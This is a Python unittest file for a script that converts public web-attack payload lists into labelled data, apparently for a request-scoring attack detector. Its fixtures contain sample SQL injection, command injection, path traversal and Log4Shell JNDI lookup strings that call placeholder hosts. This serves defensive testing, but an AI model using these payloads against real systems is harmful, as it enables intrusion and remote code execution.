"""Phase 7: payload list converter and the split's use of meta.group."""

import contextlib
import io
import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', 'scripts'))

import convert_payload_lists as cpl  # noqa: E402
from common import read_jsonl  # noqa: E402


def quiet(function, *args):
    with contextlib.redirect_stdout(io.StringIO()):
        return function(*args)


class PayloadListTests(unittest.TestCase):
    def test_skip_reasons(self):
        self.assertEqual(cpl.skip_reason(''), 'empty')
        self.assertEqual(cpl.skip_reason("'"), 'too_short')
        self.assertEqual(cpl.skip_reason('# from wapiti'), 'comment')
        self.assertEqual(cpl.skip_reason('/' + 'A' * 30), 'filler')
        self.assertEqual(cpl.skip_reason('which nc'), 'plain_text')
        self.assertIsNone(cpl.skip_reason("' or 1=1--"))
        self.assertIsNone(cpl.skip_reason('#{7*7}'))
        self.assertIsNone(cpl.skip_reason('../'))

    def test_commix_group(self):
        self.assertEqual(cpl.commix_group('%3Becho%20ABCDEF$((1%2B2))'),
                         cpl.commix_group('%3Becho%20QWERTY$((7%2B9))'))
        self.assertNotEqual(cpl.commix_group('%3Becho%20ABCDEF'),
                            cpl.commix_group('%26echo%20ABCDEF'))

    def test_convert(self):
        with tempfile.TemporaryDirectory() as tmp:
            roots = dict(seclists=os.path.join(tmp, 'sl'), patt=os.path.join(tmp, 'pa'))
            content = {
                'Fuzzing/command-injection-commix.txt':
                    '%3Becho%20ABCDEF%0A\n%3Becho%20QWERTY%0A\n%26id\n',
                'Fuzzing/Databases/SQLi/Generic-SQLi.txt': "' or 1=1--\n# a comment\n\nadmin\n' or 1=1--\n",
                'Directory Traversal/Intruder/deep_traversal.txt': '../../{FILE}\n',
                'CVE Exploits/Log4Shell.md': 'text `${jndi:ldap://x.y/a}` and ${jndi:dns://z}\n',
            }
            for source, rel, _ in cpl.FILES + [cpl.LOG4SHELL]:
                path = os.path.join(roots[source], rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                with open(path, 'w', encoding='utf-8') as f:
                    f.write(content.get(rel, ''))
            root = os.path.join(tmp, 'out')
            quiet(cpl.main, ['--seclists', roots['seclists'], '--patt', roots['patt'],
                             '--root', root])
            rows = list(read_jsonl(os.path.join(root, 'payload-lists', 'values.jsonl.gz')))
            got = {(r['value'], r['attack_type']) for r in rows}
            self.assertEqual(got, {("' or 1=1--", 'sqli'), ('%3Becho%20ABCDEF%0A', 'cmdi'),
                                   ('%26id', 'cmdi'), ('../../windows/win.ini', 'path-traversal'),
                                   ('${jndi:ldap://x.y/a}', 'log4shell'),
                                   ('${jndi:dns://z}', 'log4shell')})
            commix = [r for r in rows if r['attack_type'] == 'cmdi']
            self.assertTrue(all(r['meta']['group'].startswith('commix:') for r in commix))
            self.assertEqual(len({r['value_id'] for r in rows}), len(rows))

    def test_missing_file_fails(self):
        with tempfile.TemporaryDirectory() as tmp:
            with self.assertRaises(FileNotFoundError):
                quiet(cpl.main, ['--seclists', tmp, '--patt', tmp, '--root', tmp])



class MinLengthTests(unittest.TestCase):
    def test_short_values_left_out(self):
        import evaluate
        from common import request_record

        class Fixed:
            def score_requests(self, requests):
                for request in requests:
                    values = [dict(value=')', location='query'),
                              dict(value='abc', location='query')]
                    yield request, values, [(9.0,), (1.0,)]

        request = request_record('t:0', 'test', 'GET', '/?a=)&b=abc', [], '', 0, 'normal')
        _, _, scores = next(evaluate.MinLengthScorer(Fixed(), 3).score_requests([request]))
        self.assertEqual(scores, [(float('-inf'),), (1.0,)])
        self.assertEqual(evaluate.request_score(scores), 1.0)
        _, _, scores = next(evaluate.MinLengthScorer(Fixed(), 1).score_requests([request]))
        self.assertEqual(evaluate.request_score(scores), 9.0)


if __name__ == '__main__':
    unittest.main()
